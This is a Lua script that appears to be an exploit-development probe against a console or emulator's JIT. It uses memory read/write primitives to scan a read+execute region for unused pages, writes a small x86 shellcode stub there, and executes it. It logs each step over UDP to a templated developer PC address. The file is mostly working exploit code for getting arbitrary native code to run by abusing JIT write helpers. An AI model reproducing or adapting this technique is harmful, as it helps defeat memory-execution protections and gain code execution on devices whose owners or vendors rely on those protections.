local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"exec","c":%q%s}', c, extra or ""))
end
ev("boot", ',"pid":' .. tostring(syscall.getpid(0)))

-- ------------------------------------------------------------------
-- 0. are the jit write helpers usable at all?
-- ------------------------------------------------------------------
local buf = malloc(0x100)
memset(buf, 0, 0x100)
ev("pre_jit_write64", string.format(',"addr":"0x%X"', buf))
local okw, errw = pcall(function() jit_write64(buf, 0x1122334455667788) end)
ev("post_jit_write64", string.format(',"ok":%s,"err":%q', tostring(okw), tostring(errw)))
ev("jit_write64_back", string.format(',"v":"0x%X"', jit_read64(buf)))

-- jit_memcpy path through the RW staging buffer
local scratch = SHELLCODE_SCRATCH
write64(scratch, 0x8877665544332211)
local okc, errc = pcall(function() jit_memcpy(buf + 8, scratch, 8) end)
ev("jit_memcpy_test", string.format(',"ok":%s,"err":%q,"v":"0x%X"', tostring(okc), tostring(errc), jit_read64(buf + 8)))

-- ------------------------------------------------------------------
-- 1. scan the 256 KB R+X window for unused filler
-- ------------------------------------------------------------------
local base, tail = 0x9009D8000, 0x900A18000
local fillers = {}
local first_code, last_code = nil, nil
for a = base, tail - 0x1000, 0x1000 do
    local v0 = jit_read64(a)
    local cls = "code"
    if v0 == 0xB0F0B0F0B0F0B0F0 then cls = "b0f0"
    elseif v0 == 0x0B0F0B0F0B0F0B0F then cls = "ud2"
    elseif v0 == 0 then cls = "zero"
    end
    if cls == "code" then
        if not first_code then first_code = a end
        last_code = a
    else
        fillers[#fillers + 1] = a
    end
end
ev("scan256_summary", string.format(',"first_code":"0x%X","last_code":"0x%X","fillers":%d',
    first_code or 0, last_code or 0, #fillers))
for i = 1, math.min(#fillers, 12) do
    local a = fillers[#fillers - i + 1]
    ev("scan256_tail", string.format(',"addr":"0x%X","v":"0x%X"', a, jit_read64(a)))
end

-- ------------------------------------------------------------------
-- 2. write + run a tiny stub somewhere in that window
-- ------------------------------------------------------------------
local target = 0
if #fillers > 0 then
    target = fillers[#fillers]           -- highest filler page
elseif first_code then
    target = 0x900A14000                 -- EE_PROG_BASE, best guess
end

if target ~= 0 then
    ev("target", string.format(',"addr":"0x%X","before":"0x%X"', target, jit_read64(target)))
    local sc = string.char(0xB8, 0x37, 0x13, 0x00, 0x00, 0xC3)
    jit_write_buffer(target, sc)
    ev("readback", string.format(',"v":"0x%X"', jit_read64(target)))
    ev("pre_exec", string.format(',"addr":"0x%X"', target))
    local ok, res = pcall(function()
        local fn = jit_func_wrap(target)
        return fn()
    end)
    ev("post_exec", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok), tonumber(res) or 0))
else
    ev("no_target")
end

ev("done")
